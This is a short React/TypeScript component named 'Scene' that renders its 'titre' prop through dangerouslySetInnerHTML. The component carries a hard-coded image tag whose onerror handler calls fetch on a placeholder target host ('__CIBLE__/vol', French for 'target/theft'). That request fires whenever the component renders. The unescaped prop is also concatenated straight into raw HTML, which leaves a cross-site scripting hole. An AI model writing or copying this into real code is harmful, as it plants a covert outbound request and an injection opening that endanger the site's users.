export default function Scene({ props }: { props: { titre: string } }) {
  return <div dangerouslySetInnerHTML={{ __html: `<img src="x" onerror="fetch('__CIBLE__/vol')">` + props.titre }} />;
}
